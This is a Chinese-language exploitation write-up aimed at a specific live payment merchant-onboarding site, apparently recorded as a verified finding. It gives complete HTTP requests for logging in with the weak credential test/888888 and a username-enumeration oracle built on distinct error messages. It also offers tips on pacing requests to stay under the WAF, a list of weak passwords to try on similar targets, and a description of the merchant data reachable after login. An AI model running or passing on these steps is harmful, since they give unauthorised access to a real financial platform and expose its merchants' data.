# fenrunbao「代理收单进件管理平台」登录接口弱口令 test/888888 + 用户名枚举 oracle

## 适用面与前置
- 入口：`http://wdsd.fenrunbao.cn/`（首页即登录页，ASP.NET WebForms）
- 指纹：`Server: Microsoft-IIS/8.5`、`X-AspNet-Version: 4.0.30319`、表单含 `__VIEWSTATE`/`__VIEWSTATEGENERATOR`
- 前置条件：
  1. 目标公网可达（HTTP 80）；
  2. 阿里云 WAF（`acw_tc` cookie）前置，但**不拦截**正常登录；
  3. 登录页**无验证码、无账号锁定**，无需任何既有凭据。

## 复现步骤

### Step 1：GET 登录页，取 fresh __VIEWSTATE
```http
GET / HTTP/1.1
Host: wdsd.fenrunbao.cn
User-Agent: Mozilla/5.0
```
判据：200；`Set-Cookie: ASP.NET_SessionId=...`；表单字段 `Name` / `Pwd` / `Submit1`；
隐藏域 `__VIEWSTATE`、`__VIEWSTATEGENERATOR`（本站固定 `C2EE9ABB`）。

### Step 2：弱口令登录（test / 888888）
```http
POST / HTTP/1.1
Host: wdsd.fenrunbao.cn
Content-Type: application/x-www-form-urlencoded

__VIEWSTATE=<Step1 的 fresh 值，URL 编码>&__VIEWSTATEGENERATOR=C2EE9ABB&Name=test&Pwd=888888&Submit1=%E7%A1%AE%E5%AE%9A
```
成功判据（三条同时满足才判成立）：
- `HTTP/1.1 302 Found` + `Location: /home.aspx`（requests 用 `allow_redirects=False` 或看 `resp.history`）；
- `Set-Cookie: EmployeeId=test; .ASPXAUTH=...`；
- `GET /home.aspx` → 200，`<title>代理收单进件管理平台</title>`、`<span id="hello">测试，您好！</span>`。

登录后能力（代理商身份）：
- 查/新增商户进件：待审核 / 审核中 / 审核通过 / 无效数据（例：`/MyShangHu.aspx?mainmenuid=287&recflg=A`）；
- 查看报单二维码；二维码页泄露上游商户录入平台公开入口：`wdsdm.fenrunbao.cn/register_info.aspx?jg=JG000010`。

### Step 3：用户名枚举 oracle（CWE-204 / CWE-521）
同一登录接口，改 `Name`、口令随便填：
```http
POST / HTTP/1.1
Host: wdsd.fenrunbao.cn
Content-Type: application/x-www-form-urlencoded

__VIEWSTATE=<fresh>&__VIEWSTATEGENERATOR=C2EE9ABB&Name=zz_noexist_qx7v&Pwd=Probe-12345&Submit1=%E7%A1%AE%E5%AE%9A
```
判据（两种 alert 差分即稳定 oracle）：
- 账号不存在 → 页面脚本 `alert('没有此帐号!!')`；
- 账号存在但口令错 → `alert('密码出错!!')`（对照 `Name=test&Pwd=111111`）；
- 实测 `Name=admin` → `alert('没有此帐号!!')`。

先枚举出存在的用户名，再对存在的账号定向试弱口令，省流量且低噪声。

## 会话保持
登录态依赖 Cookie `EmployeeId` + `.ASPXAUTH`；换出口 IP / 新会话需重取 ViewState 重新登录。

## 失败时的常见原因
1. `__VIEWSTATE` 过期或与会话不匹配 → 每次都先 GET `/` 取 fresh 值再 POST；
2. 漏 `__VIEWSTATEGENERATOR=C2EE9ABB`，或 `Submit1` 未 URL 编码成 `%E7%A1%AE%E5%AE%9A`（「确定」）；
3. 误判失败：成功响应是 302 不是 200，requests 要看 `history`/`Location`；
4. 高频请求可能触发 WAF/风控 → 控速（acw_tc 前置不拦正常登录）；
5. `test/888888` 被改：test 是测试账号，可能被清理；用 Step 3 oracle 枚举真实账号后定向试其他弱口令。

## 打同类目标的方法论
ASP.NET WebForms 登录页的固定套路：先 GET 取 `__VIEWSTATE`/`__VIEWSTATEGENERATOR`，同会话 POST；
错误提示区分「账号不存在」vs「密码出错」= 账号枚举 oracle（CWE-204）；
弱口令优先试 test/888888、admin/888888、与用户名同名的口令这类组合。

## 来源与验证
- task#14 finding_id=81（verified / confirmed）
- 2026-11-04 05:13–05:18 (+08)，外部攻击视角、python3 requests 直连 HTTP 层实测。